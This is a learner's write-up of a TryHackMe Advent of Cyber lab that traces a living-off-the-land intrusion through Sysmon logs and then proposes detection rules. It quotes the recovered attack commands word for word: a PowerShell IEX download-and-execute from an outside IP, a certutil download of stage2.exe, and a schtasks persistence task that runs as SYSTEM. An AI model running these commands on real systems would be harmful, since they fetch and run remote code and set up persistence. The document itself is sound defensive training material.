# Advent of Cyber Day 18: Homemade
**Date**: 2026-12-19
**Time spent**: 1 hr
**Platform**: TryHackMe

## Goal
Analyse unusual outbound network activity from WAREVILLE-DSKTP-007 (Marge Reeves' workstation) by walking through the logs stage by stage.

## Concept
Living Off the Land (LOTL) attacks use legitimate, pre-installed OS tools (LOLBins) to run malicious code and move through a network. They are hard to detect because:
1. Signature-based AV has nothing to match, since the binaries are legitimate.
2. They leave less forensic residue than custom malware.
3. The binaries are digitally signed by a trusted vendor.

These attacks often begin with phishing.

Common LOLBins: `certutil.exe`, `bitsadmin.exe`, `curl.exe`

## Investigation
1. **Stage 1: Encoded PowerShell**
   - Opened `task3-logs.evtx` and reviewed events one by one.
   - Sysmon Event ID 1 (Process Create) red flags in the command line:
     - `-w hidden`: runs PowerShell with no visible window.
     - `-ec`: the command is Base64-encoded to hide its intent.
     - Parent process was `C:\Windows\Explorer.EXE`, meaning a user launched it, consistent with phishing.
   - Decoded in CyberChef (From Base64 → Decode text, UTF-16LE):
     ```
     iEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
     ```
     This downloads a script from a remote host and executes it in memory.

2. **Stage 2: Payload download**
   - Opened `task4-logs.evtx`, Events 1 and 3.
   - `certutil.exe -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe`
   - certutil was spawned by the encoded PowerShell command.
   - Sysmon Event ID 11 (File Created) shows where the file was saved.

3. **Stage 3: Persistence**
   - Opened `task5-logs.evtx`, searched (Ctrl+F) for `/create`.
   - `schtasks.exe` registered a task to run `C:\Windows\stage2.exe` at logon as SYSTEM (`/ru SYSTEM`).


## Detection Ideas
- Alert on `powershell.exe` with `-ec`/`-enc` plus `-w hidden`.
- Alert on `certutil.exe` with `-urlcache` or `-split`.
- Alert on `schtasks /create` with `/ru SYSTEM` pointing at user-writable or unusual paths.
- Correlate the chain: Explorer → PowerShell → certutil → schtasks.

## Key Takeaways
1. LOTL attacks abuse legitimate OS utilities instead of relying only on custom tools.
2. LOLBAS is a useful reference for Windows binaries and their documented abuse techniques.
3. Base64 is encoding, not encryption, so encoded commands can be decoded and inspected.
4. `IEX` is an alias for `Invoke-Expression` and can execute downloaded script content.
5. Detecting behaviour and correlating events is more reliable than trusting a binary's name or signature.
